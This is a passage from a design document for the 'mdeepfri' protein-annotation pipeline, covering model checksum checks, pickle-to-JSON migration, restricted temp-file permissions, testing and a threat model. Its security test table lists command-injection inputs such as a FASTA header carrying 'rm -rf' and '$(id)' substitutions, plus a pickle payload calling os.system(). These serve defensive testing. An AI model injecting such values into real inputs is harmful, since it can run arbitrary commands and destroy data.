    if actual != expected_sha256:
        raise ModelProvenanceError(
            f"Model checksum mismatch for {model_path}:\n"
            f"  Expected: {expected_sha256}\n"
            f"  Actual:   {actual}\n"
            f"The model file may be corrupted or tampered with. "
            f"Re-download with: mdeepfri get-models --overwrite")

    return True


def verify_all_models(weights_dir: str, version: str = "1.1") -> dict:
    """Verify all model files in a weights directory."""
    with open(CHECKSUM_FILE) as f:
        checksums = json.load(f)

    if checksums["version"] != version:
        raise ModelProvenanceError(
            f"Checksum file version {checksums['version']} "
            f"does not match requested version {version}")

    results = {"verified": 0, "failed": 0, "missing": 0}

    for model_name, info in checksums["models"].items():
        model_path = Path(weights_dir) / model_name
        if not model_path.exists():
            results["missing"] += 1
            logger.warning("Model file missing: %s", model_path)
            continue

        try:
            # Verify file size first (fast check)
            actual_size = model_path.stat().st_size
            if actual_size != info["size_bytes"]:
                raise ModelProvenanceError(
                    f"Model {model_name}: size mismatch "
                    f"(expected {info['size_bytes']}, got {actual_size})")

            verify_model_checksum(model_path, info["sha256"])
            results["verified"] += 1
        except ModelProvenanceError as e:
            results["failed"] += 1
            logger.error("Model verification failed: %s", e)

    return results


def download_models_secure(output_dir: str, version: str = "1.1",
                           verify: bool = True):
    """Download model weights with integrity verification."""
    import urllib.request

    with open(CHECKSUM_FILE) as f:
        checksums = json.load(f)

    output_path = Path(output_dir)
    output_path.mkdir(parents=True, exist_ok=True)

    for model_name, info in checksums["models"].items():
        model_path = output_path / model_name

        # Download via HTTPS only
        url = info["source_url"]
        if not url.startswith("https://"):
            raise ModelProvenanceError(
                f"Refusing to download model from non-HTTPS URL: {url}")

        logger.info("Downloading %s from %s", model_name, url)
        urllib.request.urlretrieve(url, model_path)

        if verify:
            verify_model_checksum(model_path, info["sha256"])
            logger.info("Verified checksum for %s", model_name)
```

**Integration with CLI:**
```bash
# Default: download and verify
mdeepfri get-models -o weights/ -v 1.1

# Explicit verification of existing models
mdeepfri get-models -o weights/ -v 1.1 --verify-only

# Skip verification (not recommended, requires explicit opt-in)
mdeepfri get-models -o weights/ -v 1.1 --no-verify
```

**At inference time:** The Predictor class verifies model checksums before loading ONNX sessions (configurable via `--no-verify` for air-gapped environments where models are pre-validated).

### 8.4 Error-ID Blocklist Tamper Protection (Threat: Manipulated Pickle File)

**Problem:** The `highquality_clust30_error_ids.pkl` file is a pickled Python set of structure IDs known to cause segmentation faults during FoldComp decompression. This file is loaded via `pickle.load()` (pipeline.py lines 435-436), which is a **critical security vulnerability**: `pickle.load()` can execute arbitrary Python code. A tampered pickle file could run arbitrary commands when loaded.

**Solution: Replace pickle with JSON and add integrity verification:**

```python
# Migration: convert pickle to JSON (one-time)
import pickle, json

with open("highquality_clust30_error_ids.pkl", "rb") as f:
    error_ids = pickle.load(f)

# Verify the loaded data is actually a set of strings
assert isinstance(error_ids, (set, list))
assert all(isinstance(x, str) for x in error_ids)

with open("highquality_clust30_error_ids.json", "w") as f:
    json.dump(sorted(list(error_ids)), f, indent=2)
```

**Hardened loading implementation:**

```python
import json
import hashlib
from pathlib import Path

# SHA-256 hash of the canonical error_ids JSON file, shipped with the package
EXPECTED_ERROR_IDS_HASH = "abc123...pinned_hash..."


def load_error_ids(data_path: Path) -> set:
    """
    Load the error ID blocklist with integrity verification.

    Uses JSON (not pickle) to prevent arbitrary code execution.
    Verifies file hash against pinned expected value.
    """
    error_ids_path = data_path / "highquality_clust30_error_ids.json"

    if not error_ids_path.exists():
        logger.warning(
            "Error ID blocklist not found at %s. "
            "Broken structures in highquality_clust30 will not be filtered.",
            error_ids_path)
        return set()

    # Verify file integrity
    with open(error_ids_path, "rb") as f:
        content = f.read()

    actual_hash = hashlib.sha256(content).hexdigest()
    if actual_hash != EXPECTED_ERROR_IDS_HASH:
        raise SecurityError(
            f"Error ID blocklist integrity check failed:\n"
            f"  Expected hash: {EXPECTED_ERROR_IDS_HASH}\n"
            f"  Actual hash:   {actual_hash}\n"
            f"The file may have been tampered with. "
            f"Reinstall the package: pip install --force-reinstall mdeepfri")

    # Load as JSON (safe deserialization)
    error_ids = json.loads(content)

    # Validate structure: must be a list of strings
    if not isinstance(error_ids, list):
        raise SecurityError("Error ID blocklist is not a list")
    if not all(isinstance(x, str) for x in error_ids):
        raise SecurityError("Error ID blocklist contains non-string values")

    return set(error_ids)
```

**Package-level protection:**
- The `highquality_clust30_error_ids.json` file is shipped as a package data file in `pyproject.toml`
- The pinned hash is embedded in the Python source code (not in a separate file that could be co-tampered)
- The hash is verified at load time in `pipeline.py`

### 8.5 Intermediate File Security in Shared-Compute Environments (Threat: Unauthorized Access)

**Problem:** On shared HPC clusters and multi-tenant cloud environments, intermediate files created by the pipeline may be readable by other users. These files include:
- MMseqs2 temporary databases (containing query protein sequences)
- MMseqs2 search results (revealing which proteins are in the dataset and their homologs)
- Extracted FASTA files from FoldComp databases
- Prediction matrices (full GO term scores for every protein)
- Temporary directories created via `tempfile.TemporaryDirectory()`

Protein sequences from clinical metagenomics samples may be subject to data protection regulations (e.g., GDPR for European patient data).

**Solution: Restricted file permissions and secure temporary directories:**

```python
import os
import stat
import tempfile
from pathlib import Path


def create_secure_tmpdir(base_dir: str = None) -> str:
    """
    Create a temporary directory with restricted permissions (700).

    On shared-compute systems, this prevents other users from
    reading intermediate files containing query sequences.
    """
    tmpdir = tempfile.mkdtemp(dir=base_dir, prefix="mdeepfri_")
    os.chmod(tmpdir, stat.S_IRWXU)  # 700: owner read/write/execute only
    return tmpdir


def secure_write(filepath: str, content: str, mode: str = "w"):
    """Write a file with restricted permissions (600)."""
    fd = os.open(filepath, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, mode) as f:
        f.write(content)


def secure_output_directory(output_path: str, secure: bool = True):
    """Create output directory with appropriate permissions."""
    path = Path(output_path)
    path.mkdir(parents=True, exist_ok=True)
    if secure:
        os.chmod(path, stat.S_IRWXU)  # 700
```

**Integration with pipeline:**

```python
# In pipeline.py — hierarchical_database_search:
def hierarchical_database_search(query_file, output_path, databases,
                                  threads=1, secure_tmpdir=False, **kwargs):
    # Use secure temp directory if requested
    tmpdir_base = None
    if secure_tmpdir:
        tmpdir_base = create_secure_tmpdir(str(output_path))
        logger.info("Using secure temporary directory: %s", tmpdir_base)

    # ... existing search logic, passing tmpdir_base to MMseqs2 search
```

```python
# In mmseqs.py — QueryFile.search:
def search(self, database_path, tmpdir=None, **kwargs):
    # Use secure tmpdir if provided
    with tempfile.TemporaryDirectory(dir=tmpdir) as tmp_path:
        if self.sequences:
            fasta_path = Path(tmp_path) / "filtered_query.fa"
            # Write with restricted permissions
            fd = os.open(str(fasta_path),
                         os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
            with os.fdopen(fd, "w") as f:
                for seq_id, seq in self.sequences.items():
                    f.write(f">{seq_id}\n{seq}\n")
```

**CLI integration:**
```bash
# Enable secure temp directory (recommended for shared HPC)
mdeepfri predict-function \
  -i proteins.fasta \
  -o results/ \
  -w weights/ \
  -t 8 \
  --secure-tmpdir

# Specify custom temp directory on fast local storage
mdeepfri predict-function \
  -i proteins.fasta \
  -o results/ \
  -w weights/ \
  -t 8 \
  --tmpdir /scratch/local/$USER \
  --secure-tmpdir
```

**Cleanup:**
- The `--remove-intermediate` flag deletes all intermediate files after prediction
- When `--secure-tmpdir` is enabled, intermediate files are created with 600 permissions and the temp directory with 700
- On pipeline completion (success or failure), temporary directories are cleaned up via `finally` blocks

### 8.6 Security Audit Logging

**Optional audit log** for environments with compliance requirements:

```python
import logging
from datetime import datetime

def setup_security_audit_log(log_path: str):
    """Set up a dedicated security audit logger."""
    audit_logger = logging.getLogger("mdeepfri.security.audit")
    handler = logging.FileHandler(log_path, mode='a')
    handler.setFormatter(logging.Formatter(
        '%(asctime)s AUDIT %(levelname)s: %(message)s',
        datefmt='%Y-%m-%dT%H:%M:%S%z'))
    audit_logger.addHandler(handler)
    audit_logger.setLevel(logging.INFO)
    return audit_logger

# Events logged:
# - FASTA input validation (headers sanitized, sequences validated, rejections)
# - Model checksum verification (pass/fail, model name, expected vs actual hash)
# - Error ID blocklist verification (pass/fail, hash)
# - Contact map validation failures (query ID, target ID, failure reason)
# - Temporary directory creation and cleanup
# - File permission changes
# - Database integrity spot-check results
```

---

## 9. Storage Strategy

### 9.1 FoldComp Compression

| Database | Uncompressed | FoldComp compressed | Required? |
|----------|-------------|-------------------|-----------|
| PDB100 FASTA | ~2 GB | N/A (FASTA only) | Yes (auto-downloaded) |
| afdb_swissprot_v4 | ~60 GB | ~3 GB | Recommended |
| highquality_clust30 | ~160 GB | ~8 GB | Optional |
| esmatlas_v2023_02 | ~2 TB | ~100 GB | Optional (large) |

### 9.2 Intermediate File Management

- `--remove-intermediate` flag deletes search databases after prediction
- `--skip-matrix` uses `io.StringIO` buffers instead of disk files
- `--secure-tmpdir` creates intermediates with restricted permissions (Section 8.5)

### 9.3 Minimal Storage Configuration

- Model weights: ~500 MB
- PDB100 FASTA: ~2 GB (auto-downloaded)
- Total: ~2.5 GB minimum

### 9.4 Full Storage Configuration

- Model weights: ~500 MB
- PDB100 + afdb_swissprot_v4 + highquality_clust30: ~13 GB
- Intermediate files (can be deleted): ~5-10 GB
- Total: ~25 GB peak, ~15 GB after cleanup

---

## 10. Testing and Validation Approach

### 10.1 Unit Tests

| Component | Test | Validation |
|-----------|------|------------|
| `seq2onehot` | Known sequence → expected encoding | Alphabet order matches training encoding |
| `ContactMap` | Symmetry, binary values, diagonal | `np.allclose(cmap, cmap.T)`, all values in {0,1} |
| `DistanceMap` | Non-negative, zero diagonal, symmetric | Standard geometric properties |
| `align_contact_map` | Known alignment → expected mapped contacts | Manual verification on small examples |
| `pairwise_sqeuclidean` | Known coordinates → expected distances | Compare against scipy.spatial.distance |
| Non-standard AA substitution | Known non-standard → expected standard | MSE→MET, HYP→PRO, CSO→CYS |
| Selenocysteine removal | Sequence with U → removed | Verify removal and logging |
| `sanitize_fasta_header` | Valid headers pass, malicious headers rejected | Shell metacharacters, overlength, empty |
| `sanitize_sequence` | Valid AA sequences pass, invalid rejected | Non-AA characters, empty, overlength |
| `verify_model_checksum` | Correct file passes, tampered file fails | Bit-flip in model file detected |
| `load_error_ids` | Valid JSON passes, tampered JSON fails | Hash verification, type validation |
| `safe_shell_path` | Paths with spaces/quotes properly escaped | `shlex.quote()` behavior |
| `validate_contact_map` | Valid cmap passes, corrupted cmap fails | Density, symmetry, dimension checks |

### 10.2 Security-Specific Tests

| Test | Input | Expected Behavior |
|------|-------|-------------------|
| Shell injection via FASTA header | `>prot; rm -rf /tmp/test` | `FASTAValidationError` raised, command not executed |
| Shell injection via database path | Path with `$(command)` | `shlex.quote()` prevents execution |
| Pickle deserialization attack | Crafted pickle with `os.system()` payload | JSON-only loading, pickle file rejected |
| Model weight tampering | ONNX file with 1 flipped bit | `ModelProvenanceError` raised |
| Truncated FoldComp structure | Entry with <10 ATOM records | `FoldCompDecompressionError` raised |
| Corrupted contact map | NaN values in coordinate array | `ContactMapIntegrityError` raised |
| Non-HTTPS model download | HTTP URL for model weights | `ModelProvenanceError` raised |
| Temp directory permissions | Create tmpdir on shared filesystem | `ls -la` confirms 700 permissions |
| Intermediate file permissions | Write search results | `stat` confirms 600 permissions |
| UniProt header edge cases | `sp\|$(id)\|EXPLOIT`, `tr\|\|empty` | Sanitized or rejected |
| Overlength sequence | 100K residue protein | `FASTAValidationError` raised |
| Empty FASTA file | 0-byte file | Graceful error, no crash |

### 10.3 Integration Tests

| Test | Input | Expected Output |
|------|-------|-----------------|
| End-to-end small batch | 10 known PDB proteins with validated GO terms | Predictions match known annotations at score≥0.5 |
| CNN fallback | 10 proteins with no structural homologs | CNN predictions produced, no errors |
| PDB failure handling | Protein matching a known problematic PDB entry | Falls through to predicted DB or CNN |
| Multi-database hierarchy | 100 proteins, 3 databases | Shrinking query works; contact map validation applied |
| Contact map validation pipeline | Mix of valid and corrupted structures | Valid ones predicted, corrupted ones logged and skipped |
| Model verification on download | Fresh install | All models pass checksum verification |

### 10.4 Validation Against Known Benchmarks

**a) Known reference bacterial genomes:**
- Use OligoMM community genomes as validation set
- Compare against original DeepFRI predictions, eggNOG-mapper, and UniProt/Swiss-Prot annotations

**b) UHGP subset validation:**
- 5,000 randomly sampled UHGP proteins
- Target: ≥70% concordance with eggNOG at score≥0.2, ≥73% at score≥0.5

**c) CAFA-style evaluation:**
- Held-out PDB proteins with ≤30% identity to training set
- Target: Fmax ≥0.5 for MF-GO

**d) Contact map quality validation:**
- Compute contact map overlap (F1 score) for proteins with both predicted and transferred contact maps
- Stratify by sequence identity bins (>0.9, 0.7-0.9, 0.5-0.7, 0.3-0.5)

### 10.5 Performance Benchmarking

- Wall-clock time for 1K, 10K, 100K, 200K proteins
- Peak memory usage at each scale
- Disk I/O profile
- GPU utilization
- Scaling curve: threads vs. speedup
- **Security overhead measurement:** Time added by checksum verification, contact map validation, and input sanitization (target: <5% overhead)

---

## 11. Resource Requirements and Performance Targets

### 11.1 Minimal Configuration (Biologist's Laptop)

| Resource | Requirement |
|----------|------------|
| **CPU** | 4+ cores (Intel/AMD or Apple Silicon) |
| **RAM** | 16 GB minimum |
| **Disk** | 2.5 GB (weights + PDB100 FASTA) |
| **GPU** | Not required |
| **OS** | Linux, macOS (including ARM/Apple Silicon) |
| **Python** | 3.11 or 3.12 |

**Performance:** 200K proteins in ~24-48 hours

### 11.2 Full Configuration (HPC)

| Resource | Requirement |
|----------|------------|
| **CPU** | 16-64 cores |
| **RAM** | 64-128 GB |
| **Disk** | 50-100 GB (all databases + intermediates) |
| **GPU** | NVIDIA with ≥8 GB VRAM |
| **OS** | Linux (x86_64 for onnxruntime-gpu) |

**Performance:** 200K proteins in ~2-4 hours

**HPC-specific security considerations:**
- Use `--secure-tmpdir` on shared clusters
- Use `--tmpdir` to point to fast local scratch (NVMe) — avoids shared filesystem for sensitive intermediates
- FoldComp databases on shared filesystem are read-only (no security concern)
- Model weights can be pre-validated once and shared read-only across jobs

---

## 12. Implementation Sequencing

### Phase 1: Core Pipeline + Security Foundation (Weeks 1-3)

**Dependencies: None**

1. **Input sanitization module** (`security.py`) — FASTA header validation, sequence validation, safe shell path escaping
2. **Replace `os.system()` with `subprocess.run()`** throughout mmseqs.py — eliminate shell injection vectors
3. **ONNX model conversion + checksum generation** — Convert TF models, compute SHA-256 hashes, create `model_checksums.json`
4. **Error ID blocklist migration** — Convert pickle to JSON, compute integrity hash
5. **Cython modules** — contact_map_utils.pyx, predict.pyx
6. **MMseqs2 integration** — mmseqs.py with sanitized command execution
7. **FoldComp database management** — database.py with decompression validation
8. **Contact map validation** — Multi-layer validation in contact_map.py and bio_utils.py
9. **Pipeline orchestration** — pipeline.py with validation at each stage

**Deliverable:** Working pipeline with security hardening from day one

### Phase 2: CLI and Packaging (Weeks 3-4)

**Dependencies: Phase 1**

1. **Click CLI** — predict-function, get-models (with --verify-checksums), validate-database
2. **PyPI packaging** — pyproject.toml with JSON blocklist (not pickle)
3. **Model download with provenance verification** — HTTPS-only, checksum verification
4. **`--secure-tmpdir` and `--audit-log` flags**

**Deliverable:** `pip install mdeepfri` with security features enabled by default

### Phase 3: Interpretability and Quality (Weeks 4-6)

**Dependencies: Phase 2**

1. **Confidence stratification** with contact map validation status
2. **GO term propagation**
3. **GradCAM saliency** (post-hoc, on-demand)
4. **Alignment metadata** with integrity flags in output

### Phase 4: Workflow Integration (Weeks 6-8)

**Dependencies: Phase 2**

1. **Docker/Singularity container** — non-root user, pre-verified models
2. **Nextflow/Snakemake modules** — with `--secure-tmpdir` for HPC
3. **Documentation** — security guide, threat model, compliance considerations

### Phase 5: Optimization and Validation (Weeks 8-10)

**Dependencies: Phases 1-4**

1. **Performance profiling** — measure security overhead, optimize if >5%
2. **Security test suite** — all tests from Section 10.2
3. **Penetration testing** — adversarial FASTA inputs, tampered models, corrupted databases
4. **UHGP validation** — full 200K annotation with all validation enabled
5. **Contact map quality benchmark** — stratified by identity bins

### Phase 6: Extensibility (Weeks 10-12)

**Dependencies: Phase 5**

1. **Plugin architecture** — FeatureProvider with mandatory validate_features()
2. **API stabilization**
3. **Security documentation** — threat model, data handling policies, compliance notes for clinical metagenomics

---

## 13. Security Threat Model Summary

| Threat | Vector | Impact | Mitigation | Validation |
|--------|--------|--------|------------|------------|
| Corrupted contact maps | PDB formatting failures (~10%), FoldComp decompression errors | Wrong GO predictions (silent) | 4-layer validation: coordinates, geometry, density, audit log | Unit tests, integration tests with known bad structures |
| Shell injection via FASTA headers | `os.system()` / `run_command()` with interpolated user input | Arbitrary code execution | Input sanitization, `subprocess.run()` with arg lists, `shlex.quote()` | Injection test suite, fuzz testing |
| Tampered ONNX models | MITM on download, compromised server | Systematically biased predictions | SHA-256 checksums pinned in source, HTTPS-only download | Bit-flip tests, non-HTTPS rejection |
| Pickle deserialization | Tampered `error_ids.pkl` | Arbitrary code execution on load | JSON format with SHA-256 integrity check | Crafted pickle payload test |
| Intermediate file exposure | Shared HPC filesystem, multi-tenant cloud | Sequence data leakage (GDPR/clinical) | Restricted permissions (700/600), `--secure-tmpdir`, cleanup | Permission verification tests |
| Adversarial sequences | Overlength, invalid chars, empty | Crash, memory exhaustion, undefined behavior | Length limits, alphabet validation, graceful error handling | Edge case test suite |
